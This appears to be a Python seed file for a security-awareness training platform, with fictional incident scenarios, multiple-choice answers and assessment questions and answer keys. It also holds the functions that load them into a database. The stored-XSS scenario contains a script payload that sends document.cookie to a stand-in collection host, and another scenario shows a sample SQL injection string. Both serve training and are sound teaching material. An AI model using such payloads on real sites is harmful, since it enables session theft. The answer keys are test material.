"""Seed content for multi-domain training (6 new domains) and domain assessments.

All names, domains and organisations are fictional.
"""

from __future__ import annotations

import json

PLATFORM_SCENARIOS = [
    {
        "title": "The Network Scan Alert",
        "slug": "the-network-scan-alert",
        "description": "A flow report shows one host probing many ports on an internal server.",
        "category": "network_security",
        "difficulty": "beginner",
        "fictional_context": "You are on the monitoring shift at a fictional managed-service desk, Northgate Network Operations.",
        "message_content": (
            "[SIMULATED IDS ALERT]\n"
            "Source 10.20.4.15 -> Destination 10.20.4.20\n"
            "1,200 short TCP SYN flows to 470 different ports in 90 seconds.\n"
            "Peer host 10.20.4.15 is an approved vulnerability scanner 10.20.4.99? No.\n"
            "Asset owner has not opened a change request."
        ),
        "decision_prompt": "What is the first safe response to this alert?",
        "recommended_action": (
            "Treat it as a possible port scan from an unknown host. Verify whether a change request exists, "
            "then isolate or block the source host and escalate to the security team."
        ),
        "options": [
            {"key": "A", "correct": True, "text": "Confirm no approved scan is scheduled, then isolate the source host and escalate.", "feedback": "Correct. Many short flows to many ports from an unapproved host is a classic scan pattern."},
            {"key": "B", "correct": False, "text": "Ignore it because port scans never lead to real attacks.", "feedback": "Scans map services for follow-up exploits; they still need verification."},
            {"key": "C", "correct": False, "text": "Shut down the destination server immediately without checking.", "feedback": "That disrupts a production service before you confirm the source and scope."},
        ],
        "indicators": [
            ("Many ports contacted quickly", "Short SYN flows to hundreds of ports suggest reconnaissance."),
            ("No approved change request", "Reconnaissance by an unknown host is not routine maintenance."),
            ("Unknown source host", "An unclassified internal address needs verification before trust."),
        ],
    },
    {
        "title": "The Brute-Force Login Spike",
        "slug": "the-brute-force-login-spike",
        "description": "Flow data shows one external address repeatedly trying the SSH service on a server.",
        "category": "network_security",
        "difficulty": "intermediate",
        "fictional_context": "You support a fictional research lab, Meridian Labs, that runs a small public web server.",
        "message_content": (
            "[SIMULATED FLOW SUMMARY]\n"
            "203.0.113.44 -> 198.51.100.10:22\n"
            "3,800 connection attempts in 10 minutes, average session 0.6 seconds.\n"
            "Patch status: server runs OpenSSH with password logins enabled.\n"
            "Traffic from other destinations to port 22 is normal (about 40 logins per hour)."
        ),
        "decision_prompt": "Which response best reduces the risk?",
        "recommended_action": (
            "Rate-limit or block the source address, disable password authentication in favour of keys, and restrict SSH "
            "to a management network or VPN. Check logs for any successful login before closing the alert."
        ),
        "options": [
            {"key": "A", "correct": False, "text": "Do nothing because no login succeeded yet.", "feedback": "Failed attempts consume resources and may eventually guess a weak password."},
            {"key": "B", "correct": True, "text": "Block or rate-limit the source, check for successful logins, and move SSH to key-only access behind a VPN.", "feedback": "Correct. Containing the source and removing password logins addresses the weakness."},
            {"key": "C", "correct": False, "text": "Publish the server IP in a public alert to shame the attacker.", "feedback": "Public alerts do not block traffic and may expose infrastructure details."},
        ],
        "indicators": [
            ("High login attempt volume", "Thousands of short connections to one login port is a brute-force pattern."),
            ("Password authentication enabled", "Password logins make guessing feasible; keys are stronger."),
            ("Public exposure of management port", "SSH should be limited to trusted networks."),
        ],
    },
    {
        "title": "The Unknown Attachment",
        "slug": "the-unknown-attachment",
        "description": "A suspicious file is delivered with static indicators that suggest packed malware.",
        "category": "malware_awareness",
        "difficulty": "beginner",
        "fictional_context": "You work at the helpdesk of Harborview Logistics, a fictional delivery firm. A user forwards an attachment they did not open.",
        "message_content": (
            "[SIMULATED STATIC REPORT]\n"
            "File: invoice_march.html.exe\n"
            "Size: 812 KB · Sections: 7 · Highest section entropy: 7.9\n"
            "Imports: CreateRemoteThread, VirtualAlloc, URLDownloadToFile\n"
            "Signature: unsigned · Previous reports: none\n"
            "The user has not double-clicked the file."
        ),
        "decision_prompt": "What should you do with the file and the user's laptop?",
        "recommended_action": (
            "Do not open the file. Quarantine it, run an endpoint scan, and keep the user's laptop on a restricted network "
            "until the security team reviews it. These are static indicators, not a confirmed malware verdict."
        ),
        "options": [
            {"key": "A", "correct": False, "text": "Open it in a sandbox and then forward it to the team to hear the invoice.", "feedback": "Do not need to execute it, and files should not be forwarded around."},
            {"key": "B", "correct": True, "text": "Quarantine the file, scan the laptop and escalate the static indicators without executing it.", "feedback": "Correct. Double extension, high entropy and download APIs are strong warning signs; containment is safer than execution."},
            {"key": "C", "correct": False, "text": "Delete the email and tell the user everything is fine.", "feedback": "Deleting removes evidence and the laptop could still be exposed if the file was opened on another device."},
        ],
        "indicators": [
            ("Double extension", "invoice_march.html.exe disguises an executable as a document."),
            ("High section entropy", "Entropy near 7.9 often hints at packing or encryption."),
            ("Download and injection APIs", "Imports like URLDownloadToFile and CreateRemoteThread are common in loaders."),
        ],
    },
    {
        "title": "The Ransomware Note on a Share",
        "slug": "the-ransomware-note-on-a-share",
        "description": "A shared drive suddenly has renamed files and a payment note. You are one of the first to notice.",
        "category": "malware_awareness",
        "difficulty": "advanced",
        "fictional_context": "You work in finance at Cedarwood Labs, a fictional biotech firm with a mapped network drive.",
        "message_content": (
            "[SIMULATED INCIDENT]\n"
            "Drive S:\\ opened slowly this morning. Files now end with .locked.\n"
            "A file named READ_ME_FOR_DECRYPT.txt asks for payment in cryptocurrency within 48 hours.\n"
            "Two colleagues report the same files on their laptops.\n"
            "The shared drive is still connected and a backup job is scheduled for noon."
        ),
        "decision_prompt": "What is the correct first sequence of actions?",
        "recommended_action": (
            "Disconnect affected machines from the network and share, do not pay, alert the incident response team, "
            "preserve evidence, and verify backups are isolated and clean before any restore."
        ),
        "options": [
            {"key": "A", "correct": False, "text": "Pay the ransom quickly and keep working from the shared drive.", "feedback": "Payment funds crime and does not guarantee decryption; staying connected lets the encryption spread."},
            {"key": "B", "correct": True, "text": "Isolate affected devices and the share, escalate to incident response, preserve evidence and check isolated backups.", "feedback": "Correct. Containment and verified backups are the priority; paying is discouraged."},
            {"key": "C", "correct": False, "text": "Run the scheduled backup so a clean copy exists, then restart the affected laptops.", "feedback": "Backing up an encrypted drive overwrites good recovery points and spreads the infection."},
        ],
        "indicators": [
            ("Mass file renaming with extension", "Files ending in .locked point to ransomware encryption."),
            ("Ransom note in the share", "A payment demand confirms a ransomware incident."),
            ("Active backup job and connected share", "Continuing normal operations risks protecting or spreading encrypted data."),
        ],
    },
    {
        "title": "The Error Page With a Stack Trace",
        "slug": "the-error-page-with-a-stack-trace",
        "description": "A public web form returns a detailed traceback that exposes database errors.",
        "category": "web_security",
        "difficulty": "beginner",
        "fictional_context": "You run the small website of a fictional student society called Harborview Media Club.",
        "message_content": (
            "[SIMULATED WEB RESPONSE]\n"
            "HTTP 500 on /events?search=' OR 1=1 --\n"
            "Body includes: sqlite3.OperationalError near \"OR\": syntax error\n"
            "at /srv/app/events.py line 41: cursor.execute(\"SELECT * FROM events WHERE title LIKE '%\" + q + \"%'\")\n"
            "Server version and file paths are visible."
        ),
        "decision_prompt": "What are the two risks shown here?",
        "recommended_action": (
            "The query is built by string concatenation, so it is likely open to SQL injection, and the page leaks internal "
            "details through a stack trace. Use parameterised queries and return a generic error page in production."
        ),
        "options": [
            {"key": "A", "correct": False, "text": "Only the error page design is the problem; the query looks fine.", "feedback": "The query concatenates input directly into SQL, which is the main vulnerability."},
            {"key": "B", "correct": True, "text": "Fix the concatenated SQL with bound parameters and hide stack traces from users.", "feedback": "Correct. Parameterised queries prevent injection and generic errors stop information leakage."},
            {"key": "C", "correct": False, "text": "Change the database file name and add a bigger error banner.", "feedback": "Renaming a file neither fixes SQL injection nor stops the leak."},
        ],
        "indicators": [
            ("Input concatenated into SQL", "The code joins user input into the query string."),
            ("Database error shown to the user", "Verbose tracebacks leak internals and help attackers."),
            ("Search input reflects SQL syntax error", "A quote in the search parameter changed database parsing."),
        ],
    },
    {
        "title": "The Review That Runs Script",
        "slug": "the-review-that-runs-script",
        "description": "Product reviews accept raw HTML and one review triggers a popup for every visitor.",
        "category": "web_security",
        "difficulty": "intermediate",
        "fictional_context": "You maintain a fictional campus marketplace site where students post book reviews.",
        "message_content": (
            "[SIMULATED REVIEW SUBMISSION]\n"
            "Reviewer name: <b>Alex</b>\n"
            "Submitted content: Great book! <script>fetch('https://collect.example.net/?c='+document.cookie)</script>\n"
            "Page HTML source shows the script tag unescaped.\n"
            "The site session cookie does not have the HttpOnly flag."
        ),
        "decision_prompt": "What is the best combined fix?",
        "recommended_action": (
            "Escape all user content on output, never insert it as raw HTML, add a strict Content-Security-Policy, "
            "and mark session cookies HttpOnly. Review existing reviews for other injected payloads."
        ),
        "options": [
            {"key": "A", "correct": True, "text": "Encode review output, block raw HTML, add CSP, mark cookies HttpOnly and audit stored reviews.", "feedback": "Correct. Output encoding stops XSS and HttpOnly protects cookies even if a script slips through."},
            {"key": "B", "correct": False, "text": "Delete the single review and keep rendering other reviews as raw HTML.", "feedback": "The vulnerability remains; other submissions can still run script."},
            {"key": "C", "correct": False, "text": "Turn off JavaScript on the server.", "feedback": "It does not stop the browser from executing injected script and would not fix output encoding."},
        ],
        "indicators": [
            ("Script tag stored and rendered", "Raw HTML insertion turns user text into executable script."),
            ("Cookie readable by JavaScript", "Missing HttpOnly lets injected script steal the session."),
            ("External data collection URL", "The payload tries to send data to an outside host."),
        ],
    },
    {
        "title": "The Smart Camera on Guest Wi-Fi",
        "slug": "the-smart-camera-on-guest-wifi",
        "description": "A new office security camera still uses its printed default password and is reachable from the internet.",
        "category": "iot_security",
        "difficulty": "beginner",
        "fictional_context": "You help set up devices at a fictional small studio, Northgate Creative.",
        "message_content": (
            "[SIMULATED DEVICE REVIEW]\n"
            "Device: HarborCam C200 (fictional)\n"
            "Admin login: admin / admin (printed on leaflet)\n"
            "Mobile app UPnP port mapping: enabled by default\n"
            "Admin page answers on the office public IP:8080\n"
            "Firmware date: 2021-03"
        ),
        "decision_prompt": "Which setup change removes the biggest risks first?",
        "recommended_action": (
            "Set a unique admin passphrase, disable UPnP and internet exposure, apply the latest firmware or replace the "
            "unsupported camera, and put it on an isolated device network."
        ),
        "options": [
            {"key": "A", "correct": False, "text": "Keep the default password so staff can remember it, and turn off the LED.", "feedback": "Default credentials are scanned automatically and the LED does not protect the camera."},
            {"key": "B", "correct": True, "text": "Set a unique passphrase, close public access and UPnP, update firmware and isolate the camera on a device network.", "feedback": "Correct. Default credentials, exposed admin pages and old firmware are the main risks."},
            {"key": "C", "correct": False, "text": "Cover the lens and leave the admin page on the internet.", "feedback": "The device can still be hijacked into a botnet or used to enter the local network."},
        ],
        "indicators": [
            ("Default admin/admin login", "Printed default credentials are tried by scanners."),
            ("Admin page reachable from internet", "Management interfaces should stay on a local network."),
            ("Old firmware and UPnP enabled", "Unpatched firmware plus automatic port mapping widen exposure."),
        ],
    },
    {
        "title": "The Unencrypted Sensor Feed",
        "slug": "the-unencrypted-sensor-feed",
        "description": "Temperature sensors in a fictional greenhouse send readings over plain HTTP to a dashboard.",
        "category": "iot_security",
        "difficulty": "intermediate",
        "fictional_context": "You volunteer on a fictional community garden project called Cedar Square Growers.",
        "message_content": (
            "[SIMULATED NETWORK NOTE]\n"
            "Sensor gateway 10.30.0.12 posts JSON to http://dashboard.cedarsquare.example/sensors every 30 seconds.\n"
            "All traffic is readable on the shared Wi-Fi; no client certificate is used.\n"
            "Heaters and vents listen for commands on the same unauthenticated endpoint.\n"
            "Visitors regularly use the same Wi-Fi network."
        ),
        "decision_prompt": "Why is this configuration dangerous beyond simple privacy?",
        "recommended_action": (
            "Unencrypted, unauthenticated command channels let anyone on the Wi-Fi read readings or inject fake values to "
            "trigger heaters and vents. Move traffic to TLS, authenticate devices and isolate the sensor network."
        ),
        "options": [
            {"key": "A", "correct": False, "text": "It is only a privacy issue because the readings are not secret.", "feedback": "The same channel controls heaters and vents, so forged commands can cause physical harm."},
            {"key": "B", "correct": True, "text": "Anyone on the Wi-Fi can read data and send fake commands to heaters and vents; encrypt and authenticate device traffic.", "feedback": "Correct. Insecure communication turns sensor data and actuation into an easy attack path."},
            {"key": "C", "correct": False, "text": "Ask visitors to turn off Wi-Fi when the heaters are running.", "feedback": "Policy alone does not secure the protocol; encryption and network isolation are required."},
        ],
        "indicators": [
            ("Plain HTTP telemetry", "Readable traffic exposes readings and commands to anyone on the network."),
            ("No device authentication", "Unauthenticated endpoints accept forged sensor or command messages."),
            ("Shared network with visitors", "Untrusted users share the same broadcast domain as control devices."),
        ],
    },
    {
        "title": "The Shared Admin Account",
        "slug": "the-shared-admin-account",
        "description": "A small team shares one administrator login for its fictional content platform.",
        "category": "identity_access",
        "difficulty": "beginner",
        "fictional_context": "You join the editorial team of a fictional campus magazine called Lakeside Review.",
        "message_content": (
            "[SIMULATED TEAM NOTE]\n"
            "CMS admin account: editor@lakesidereview.example · password kept in a pinned group chat.\n"
            "All five editors use the same account every day.\n"
            "A former intern still knows the password.\n"
            "No sign-in history shows who changed what."
        ),
        "decision_prompt": "What is the best access control improvement?",
        "recommended_action": (
            "Give each person a named account with only the roles they need, remove the shared password, enable "
            "multi-factor authentication and revoke the former intern's access."
        ),
        "options": [
            {"key": "A", "correct": True, "text": "Create individual named accounts with least-privilege roles, remove the shared login, enable MFA and revoke old access.", "feedback": "Correct. Named, least-privilege accounts provide accountability and easy revocation."},
            {"key": "B", "correct": False, "text": "Change the shared password and post it again in the group chat.", "feedback": "A shared secret still hides who did what and stays hard to revoke."},
            {"key": "C", "correct": False, "text": "Keep the shared login and add a rule that editors must be honest.", "feedback": "Policy without technical identity controls cannot enforce accountability."},
        ],
        "indicators": [
            ("Shared credentials", "One login for many people removes accountability and makes revocation impossible."),
            ("Password in a chat", "Secrets stored in group chat can be copied by anyone who was ever in the group."),
            ("Former member retains access", "Stale access should be removed immediately when a person leaves."),
        ],
    },
    {
        "title": "The Orphaned Admin Role",
        "slug": "the-orphaned-admin-role",
        "description": "A departing volunteer keeps an administrator role months after leaving the project.",
        "category": "identity_access",
        "difficulty": "intermediate",
        "fictional_context": "You review accounts for a fictional student robotics club that uses a shared cloud dashboard.",
        "message_content": (
            "[SIMULATED ACCESS REVIEW]\n"
            "Account: robotics-alumni@club.example · Role: Workspace Administrator\n"
            "Last sign-in: 7 months ago · Owner left the club in May\n"
            "The dashboard stores member contact details and event payment records.\n"
            "No review of roles has happened since the account was created."
        ),
        "decision_prompt": "What is the correct access review action?",
        "recommended_action": (
            "Disable or delete the orphaned account, revoke its sessions and review other admin roles on a regular schedule so only current members keep access."
        ),
        "options": [
            {"key": "A", "correct": True, "text": "Deactivate the unused admin account, remove its access and schedule periodic access reviews.", "feedback": "Correct. Stale privileged accounts are an easy way into sensitive data."},
            {"key": "B", "correct": False, "text": "Leave the account active in case the former member returns.", "feedback": "Dormant accounts should not keep privileged access; access can be granted again later."},
            {"key": "C", "correct": False, "text": "Change only the display name of the account and keep the role.", "feedback": "Renaming does not remove access or sessions."},
        ],
        "indicators": [
            ("Privileged account with no recent sign-in", "Dormant admin accounts are valuable targets."),
            ("Owner has left the organisation", "Access should be revoked when a person departs."),
            ("No periodic access review", "Unreviewed roles accumulate over time."),
        ],
    },
    {
        "title": "The Reused Team Password",
        "slug": "the-reused-team-password",
        "description": "A project password is reused across tools and appears in a public repository commit.",
        "category": "password_security",
        "difficulty": "intermediate",
        "fictional_context": "You are a student dev on a fictional course project using a Git host and a shared database.",
        "message_content": (
            "[SIMULATED REPOSITORY FINDING]\n"
            "config/settings.py committed six months ago contains DB_PASSWORD = \"Spring2024!\"\n"
            "The same password is used for the Git account, the hosting dashboard and the database.\n"
            "No multi-factor authentication is enabled on any of these services."
        ),
        "decision_prompt": "What should you do first?",
        "recommended_action": (
            "Rotate the database password immediately, remove the secret from the repository and its history, use unique "
            "passwords stored in a password manager, and enable multi-factor authentication on each account."
        ),
        "options": [
            {"key": "A", "correct": False, "text": "Delete the file in a new commit and keep using the same password.", "feedback": "The old commit still contains the secret, and the exposed password is already compromised."},
            {"key": "B", "correct": True, "text": "Rotate the password now, purge it from history, stop reusing passwords and enable MFA.", "feedback": "Correct. Exposure means immediate rotation, then removing the secret and preventing reuse."},
            {"key": "C", "correct": False, "text": "Make the repository private and assume nobody saw the password.", "feedback": "Private repositories can still be cloned or leaked; rotation is required."},
        ],
        "indicators": [
            ("Secret committed to source control", "Repository history preserves secrets even after later edits."),
            ("Password reuse across services", "One leak then unlocks every service with the same password."),
            ("No multi-factor authentication", "MFA would block sign-in even if the password is exposed."),
        ],
    },
    {
        "title": "The Suspicious Password Reset Link",
        "slug": "the-suspicious-password-reset-link",
        "description": "A learner receives a reset link they did not request and is asked to forward it to an assistant.",
        "category": "password_security",
        "difficulty": "beginner",
        "fictional_context": "You are a student at a fictional college that uses an online learning portal.",
        "message_content": (
            "Email subject: Password reset requested for your portal account\n\n"
            "You did not ask for a reset? Then ignore this email.\n"
            "Earlier in the day, a chat message from a 'portal assistant' asked you to request a reset "
            "and forward the resulting link or code to them so they could 'verify' your account."
        ),
        "decision_prompt": "What is the safe response?",
        "recommended_action": (
            "Never forward a password reset link or code. If you received a reset you did not request, use the portal's "
            "official support channel and make sure your password is unique and multi-factor enabled."
        ),
        "options": [
            {"key": "A", "correct": False, "text": "Forward the reset link to the assistant to verify your account.", "feedback": "A reset link or code lets the receiver take over your account."},
            {"key": "B", "correct": True, "text": "Keep the link private, ignore the assistant request and contact the portal through its official channel.", "feedback": "Correct. Reset links are for your own use and never for forwarding."},
            {"key": "C", "correct": False, "text": "Post the link in the class group chat to ask if it is safe.", "feedback": "Publicly posting a live reset link exposes your account to everyone in the chat."},
        ],
        "indicators": [
            ("Reset requested by someone else", "Unexpected resets can mean another party is trying to access your account."),
            ("Request to forward a link or code", "No real assistant needs your reset link or verification code."),
            ("Chat request instead of official support", "Official support uses a verified channel, not a random chat message."),
        ],
    },
]

QUESTION_BANK: list[dict] = [
    {
        "slug": "phishing-social-assessment",
        "title": "Phishing and social engineering assessment",
        "domain": "phishing_social",
        "difficulty": "beginner",
        "description": "Check your ability to spot urgency, impersonation and unsafe verification paths.",
        "questions": [
            {
                "prompt": "An email from your bank asks you to confirm your card PIN through a link within 20 minutes. What is the safest action?",
                "options": [("A", "Enter the PIN on the linked page"), ("B", "Call the number on the back of your card"), ("C", "Reply to the email for confirmation")],
                "correct": "B",
                "explanation": "Banks never ask for a PIN, and a number you find yourself reaches the real bank.",
            },
            {
                "prompt": "A message from a director asks for gift cards and says to keep it secret from finance. What is the main warning sign?",
                "options": [("A", "The request uses correct spelling"), ("B", "Secrecy and an unusual payment method"), ("C", "It was sent during working hours")],
                "correct": "B",
                "explanation": "Secrecy removes verification, and gift cards are a common irreversible payment method for scams.",
            },
            {
                "prompt": "A text says a parcel is held and links to a shortened URL. You are not sure you ordered anything. What should you do?",
                "options": [("A", "Open the link to check the address"), ("B", "Check your order in the retailer's own app"), ("C", "Reply with your postcode")],
                "correct": "B",
                "explanation": "Short links hide their destination; the retailer's app is an independent source of truth.",
            },
            {
                "prompt": "A helpdesk chat asks for your password to fix your account before noon. What is correct?",
                "options": [("A", "Send the password before noon"), ("B", "Decline and contact IT through the official directory"), ("C", "Send only half of the password")],
                "correct": "B",
                "explanation": "Support staff never need your password; verify the person through a known channel.",
            },
            {
                "prompt": "Which statement about suspicious message analysis is true?",
                "options": [("A", "A low risk score proves the message is safe"), ("B", "Heuristic warning signs and model scores are different kinds of evidence"), ("C", "You should paste real passwords to get accurate results")],
                "correct": "B",
                "explanation": "Model outputs are estimates and heuristic rules are separate. Never paste real secrets.",
            },
        ],
    },
    {
        "slug": "network-security-assessment",
        "title": "Network security assessment",
        "domain": "network_security",
        "difficulty": "intermediate",
        "description": "Flow analysis, reconnaissance, brute force and detection concepts.",
        "questions": [
            {
                "prompt": "One internal host sends 1,200 short TCP SYN flows to 470 ports on a server in 90 seconds. What pattern is this?",
                "options": [("A", "Normal web browsing"), ("B", "Port scanning"), ("C", "A backup transfer")],
                "correct": "B",
                "explanation": "Many short connections to many ports from one host is a reconnaissance scan pattern.",
            },
            {
                "prompt": "Which control most reduces the risk of SSH brute force?",
                "options": [("A", "Longer server hostnames"), ("B", "Key-based authentication and rate limiting"), ("C", "Disabling logging")],
                "correct": "B",
                "explanation": "Disabling password logins and limiting attempts removes the brute-force path.",
            },
            {
                "prompt": "A network-flow classifier flags 12 of 400 uploaded flows as DDoS. What should you do with the result?",
                "options": [("A", "Treat it as confirmed proof of an attack"), ("B", "Review flagged flows and verify with other evidence"), ("C", "Ignore it because models are always wrong")],
                "correct": "B",
                "explanation": "Model output is an estimate. Flagged flows are leads that need analyst review.",
            },
            {
                "prompt": "Why should training and test data splits be separate?",
                "options": [("A", "To evaluate the model on unseen rows"), ("B", "To increase file size"), ("C", "To make sure all rows are memorised")],
                "correct": "A",
                "explanation": "A held-out test split measures generalisation instead of memorisation.",
            },
            {
                "prompt": "Cordon analyses uploaded network-flow CSV files. Which claim is honest?",
                "options": [("A", "It performs live packet capture in real time"), ("B", "It analyses uploaded flow records only and does not monitor live traffic"), ("C", "It blocks attacks automatically")],
                "correct": "B",
                "explanation": "The module classifies uploaded flow datasets; it is not a live network monitor or blocker.",
            },
        ],
    },
    {
        "slug": "malware-awareness-assessment",
        "title": "Malware and ransomware awareness assessment",
        "domain": "malware_awareness",
        "difficulty": "beginner",
        "description": "Static indicators, safe handling and ransomware first response.",
        "questions": [
            {
                "prompt": "A file is named invoice_march.html.exe. What does the double extension suggest?",
                "options": [("A", "It is a compressed document"), ("B", "It is likely a disguised executable"), ("C", "It is safe because it mentions an invoice")],
                "correct": "B",
                "explanation": "Files ending in .exe are executables; extra names are used to look like documents.",
            },
            {
                "prompt": "You receive a suspicious file for analysis. What should you never do?",
                "options": [("A", "Calculate a hash"), ("B", "Execute it on your workstation"), ("C", "Quarantine it and escalate")],
                "correct": "B",
                "explanation": "Never execute untrusted files. Use static features and isolated analysis.",
            },
            {
                "prompt": "Files on a shared drive are renamed with .locked and a ransom note appears. What is your first priority?",
                "options": [("A", "Pay the ransom"), ("B", "Isolate affected devices and escalate"), ("C", "Run the backup job immediately")],
                "correct": "B",
                "explanation": "Contain the spread first; never pay or overwrite clean backups.",
            },
            {
                "prompt": "High section entropy in a static report often indicates what?",
                "options": [("A", "Packed or encrypted content"), ("B", "A very old compiler"), ("C", "A signed document")],
                "correct": "A",
                "explanation": "Very high entropy often comes from packing or encryption, a common malware technique.",
            },
            {
                "prompt": "Cordon's malware module returns a label and confidence. What does that mean?",
                "options": [("A", "The file is verified malware"), ("B", "A model prediction based on static features, not a verified malware identification"), ("C", "Cordon executed the file safely")],
                "correct": "B",
                "explanation": "The result is a static-feature model estimate and must be labelled as such.",
            },
        ],
    },
    {
        "slug": "web-application-security-assessment",
        "title": "Web application security assessment",
        "domain": "web_security",
        "difficulty": "intermediate",
        "description": "SQL injection, XSS, broken authentication, access control, misconfiguration and file uploads.",
        "questions": [
            {
                "prompt": "What is the primary defence against SQL injection?",
                "options": [("A", "Hiding the database error page"), ("B", "Parameterised queries"), ("C", "Using shorter URLs")],
                "correct": "B",
                "explanation": "Bound parameters keep input as data and stop it changing SQL syntax.",
            },
            {
                "prompt": "A review field renders <script> tags submitted by users. Which fix is correct?",
                "options": [("A", "Output-encode user content and add a strict CSP"), ("B", "Ask users not to type brackets"), ("C", "Disable the review page")],
                "correct": "A",
                "explanation": "Encoding output prevents script execution; CSP adds defence in depth.",
            },
            {
                "prompt": "An API returns another learner's attempt when a user changes the record ID. What weakness is this?",
                "options": [("A", "Broken access control"), ("B", "Weak Wi-Fi encryption"), ("C", "Slow database index")],
                "correct": "A",
                "explanation": "The server must check that the caller owns the record, not just that they are signed in.",
            },
            {
                "prompt": "Why should uploaded files be stored outside the web root with generated names?",
                "options": [("A", "To stop uploaded scripts from executing or overwriting application files"), ("B", "To make files smaller"), ("C", "To improve database indexing")],
                "correct": "A",
                "explanation": "Generated names avoid path tricks and storing outside the web root avoids direct execution.",
            },
            {
                "prompt": "Which security header setting is a sign of good production configuration?",
                "options": [("A", "CORS allows any origin with credentials"), ("B", "Debug tracebacks shown to users"), ("C", "Explicit origin allow-list and strict security headers")],
                "correct": "C",
                "explanation": "Allow-listed origins and headers like CSP and nosniff reduce common web risks.",
            },
        ],
    },
    {
        "slug": "iot-security-assessment",
        "title": "IoT security awareness assessment",
        "domain": "iot_security",
        "difficulty": "beginner",
        "description": "Default credentials, insecure communication, exposed services, firmware and misconfiguration.",
        "questions": [
            {
                "prompt": "A new camera ships with the admin/admin login. What should you do before connecting it?",
                "options": [("A", "Change it to a unique passphrase"), ("B", "Keep it because it is printed in the manual"), ("C", "Share it only with colleagues")],
                "correct": "A",
                "explanation": "Default credentials are scanned automatically and must be replaced immediately.",
            },
            {
                "prompt": "A sensor sends readings and receives heater commands over plain HTTP on shared Wi-Fi. Why is this most dangerous?",
                "options": [("A", "Readings are slightly delayed"), ("B", "Anyone on the network can read data and inject fake commands"), ("C", "HTTP uses too much battery")],
                "correct": "B",
                "explanation": "Unencrypted, unauthenticated traffic can be read and modified, including control commands.",
            },
            {
                "prompt": "Which setting on a smart device should you review right after installation?",
                "options": [("A", "UPnP port mapping and remote cloud access"), ("B", "The device's sticker colour"), ("C", "The packaging warranty card")],
                "correct": "A",
                "explanation": "UPnP and cloud access can expose the device to the internet unintentionally.",
            },
            {
                "prompt": "A router has not received firmware updates since 2021. What is the best step?",
                "options": [("A", "Keep using it because it still works"), ("B", "Check for official updates and replace it if it is unsupported"), ("C", "Install firmware from a third-party forum")],
                "correct": "B",
                "explanation": "Unpatched firmware keeps known flaws; only official updates are safe.",
            },
            {
                "prompt": "What is the best network placement for IoT devices in a small office?",
                "options": [("A", "On the same network as critical laptops"), ("B", "On an isolated device network with restricted access"), ("C", "Directly exposed with port forwarding")],
                "correct": "B",
                "explanation": "Isolation limits lateral movement from a compromised device to work systems.",
            },
        ],
    },
    {
        "slug": "identity-access-assessment",
        "title": "Identity and access management assessment",
        "domain": "identity_access",
        "difficulty": "beginner",
        "description": "Account ownership, least privilege, MFA and revocation.",
        "questions": [
            {
                "prompt": "Five editors share one admin account. What is the main problem?",
                "options": [("A", "The password may be too long"), ("B", "No accountability or individual revocation"), ("C", "The account logs in too fast")],
                "correct": "B",
                "explanation": "Shared accounts hide who did what and cannot be revoked for one person.",
            },
            {
                "prompt": "Which principle limits what a compromised account can do?",
                "options": [("A", "Least privilege"), ("B", "Longer session timeouts"), ("C", "Shared passwords")],
                "correct": "A",
                "explanation": "Users should get only the permissions their role needs.",
            },
            {
                "prompt": "A former intern still knows an old admin password. What should happen immediately?",
                "options": [("A", "Rotate the password and revoke their sessions"), ("B", "Wait until the next audit"), ("C", "Send them a reminder not to log in")],
                "correct": "A",
                "explanation": "Access must be revoked and credentials rotated as soon as someone leaves.",
            },
            {
                "prompt": "Why should logout revoke tokens on the server?",
                "options": [("A", "So a copied token cannot be reused after logout"), ("B", "To clear the browser cache"), ("C", "To speed up the dashboard")],
                "correct": "A",
                "explanation": "Server-side revocation makes stolen or replayed tokens invalid.",
            },
            {
                "prompt": "What does multi-factor authentication protect against most directly?",
                "options": [("A", "Stolen or guessed passwords"), ("B", "Slow internet connections"), ("C", "Missing database backups")],
                "correct": "A",
                "explanation": "MFA adds a second factor, so a leaked password alone is not enough.",
            },
        ],
    },
    {
        "slug": "password-security-assessment",
        "title": "Password and authentication security assessment",
        "domain": "password_security",
        "difficulty": "beginner",
        "description": "Password reuse, storage, reset flows and safe account habits.",
        "questions": [
            {
                "prompt": "What is the safest way to store user passwords in a database?",
                "options": [("A", "Plain text with restricted access"), ("B", "A slow salted hash such as Argon2id"), ("C", "Short reversible encryption")],
                "correct": "B",
                "explanation": "Slow salted hashes make offline cracking expensive and hide original passwords.",
            },
            {
                "prompt": "A password is found in a public repository commit. What should be done first?",
                "options": [("A", "Rotate the password immediately and purge the secret from history"), ("B", "Make the repository private only"), ("C", "Delete the commit and keep using the password")],
                "correct": "A",
                "explanation": "The secret is already exposed; rotation comes first, then history cleanup.",
            },
            {
                "prompt": "Which password reset flow is safe?",
                "options": [("A", "A long-lived reset link reusable many times"), ("B", "A single-use, time-limited token sent to a verified channel"), ("C", "Asking the user to email their old password")],
                "correct": "B",
                "explanation": "Single-use, expiring tokens reduce the window for abuse.",
            },
            {
                "prompt": "Why is password reuse across services risky?",
                "options": [("A", "One breach exposes every service with the same password"), ("B", "It makes pages load slowly"), ("C", "Websites reject long passwords")],
                "correct": "A",
                "explanation": "Attackers reuse leaked credentials across banks, email and social accounts.",
            },
            {
                "prompt": "A password strength meter shows a strong score. Does that make a password secure on its own?",
                "options": [("A", "Yes, complexity is enough"), ("B", "No: uniqueness, safe storage and MFA also matter"), ("C", "Yes, if it includes a number")],
                "correct": "B",
                "explanation": "Strength helps, but reuse, leaks and missing MFA still create risk.",
            },
        ],
    },
]


def seed_platform_scenarios(db) -> int:
    from app.models import Scenario, ScenarioIndicator, ScenarioOption

    created = 0
    for data in PLATFORM_SCENARIOS:
        if db.query(Scenario.id).filter(Scenario.slug == data["slug"]).first():
            continue
        scenario = Scenario(
            title=data["title"],
            slug=data["slug"],
            description=data["description"],
            category=data["category"],
            difficulty=data["difficulty"],
            fictional_context=data["fictional_context"],
            message_content=data["message_content"],
            decision_prompt=data["decision_prompt"],
            recommended_action=data["recommended_action"],
            status="published",
        )
        db.add(scenario)
        db.flush()
        for idx, opt in enumerate(data["options"]):
            scenario.options.append(ScenarioOption(
                option_text=opt["text"],
                option_key=opt["key"],
                is_correct=opt["correct"],
                feedback=opt["feedback"],
                position=idx,
            ))
        for idx, (text, explanation) in enumerate(data["indicators"]):
            scenario.indicators.append(ScenarioIndicator(
                indicator_text=text,
                explanation=explanation,
                position=idx,
            ))
        created += 1
    return created


def seed_assessments(db) -> int:
    from app.models import Assessment, AssessmentQuestion

    created = 0
    for data in QUESTION_BANK:
        existing = db.query(Assessment).filter(Assessment.slug == data["slug"]).first()
        if existing is not None:
            continue
